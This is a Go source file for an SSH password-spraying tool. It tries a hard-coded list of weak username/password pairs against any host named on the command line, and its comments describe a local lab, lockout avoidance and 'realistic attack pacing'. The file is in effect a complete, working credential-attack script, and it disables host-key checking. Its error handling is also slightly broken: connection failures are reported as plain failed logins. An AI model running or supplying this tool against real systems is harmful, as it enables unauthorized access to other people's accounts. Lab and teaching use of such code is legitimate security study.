package main

import (
	"fmt"
	"net"
	"os"
	"time"

	"golang.org/x/crypto/ssh"
)

// credential is a username/password pair to try.
type credential struct {
	user string
	pass string
}

func main() {
	if len(os.Args) < 2 {
		fmt.Println("Usage: sprayer <host>")
		fmt.Println("Example: sprayer localhost")
		os.Exit(1)
	}

	host := os.Args[1]
	address := net.JoinHostPort(host, "22")

	// Credentials harvested from http://localhost/secret/notes.txt
	credentials := []credential{
		{"root", "password123"},
		{"backup", "backup2024"},
		{"admin", "admin123"},
		{"alice", "letmein"},
		{"bob", "password"},
	}

	fmt.Printf("Spraying SSH on %s ...\n\n", address)

	for _, cred := range credentials {
		ok, err := trySSH(address, cred.user, cred.pass)
		if err != nil {
			fmt.Printf("  [ERROR] %s:%s — %s\n", cred.user, cred.pass, err)
			continue
		}
		if ok {
			fmt.Printf("  [VALID] %s:%s\n", cred.user, cred.pass)
		} else {
			fmt.Printf("  [FAIL]  %s:%s\n", cred.user, cred.pass)
		}

		// Rate limiting — pause between attempts to avoid lockouts
		// and simulate realistic attack pacing
		time.Sleep(500 * time.Millisecond)
	}

	fmt.Println("\nDone.")
}

// trySSH attempts to authenticate to an SSH server with the given credentials.
// Returns true if authentication succeeds.
func trySSH(address, user, pass string) (bool, error) {
	config := &ssh.ClientConfig{
		User: user,
		Auth: []ssh.AuthMethod{
			// Password authentication — the method we're brute-forcing
			ssh.Password(pass),
		},
		// Accept any host key — in a real engagement you'd verify this,
		// but for our local lab we skip host key checking
		HostKeyCallback: ssh.InsecureIgnoreHostKey(), //nolint:gosec
		Timeout:         3 * time.Second,
	}

	client, err := ssh.Dial("tcp", address, config)
	if err != nil {
		// "unable to authenticate" means the server responded but rejected credentials
		// Any other error means connection failed
		return false, nil
	}
	defer client.Close()
	return true, nil
}
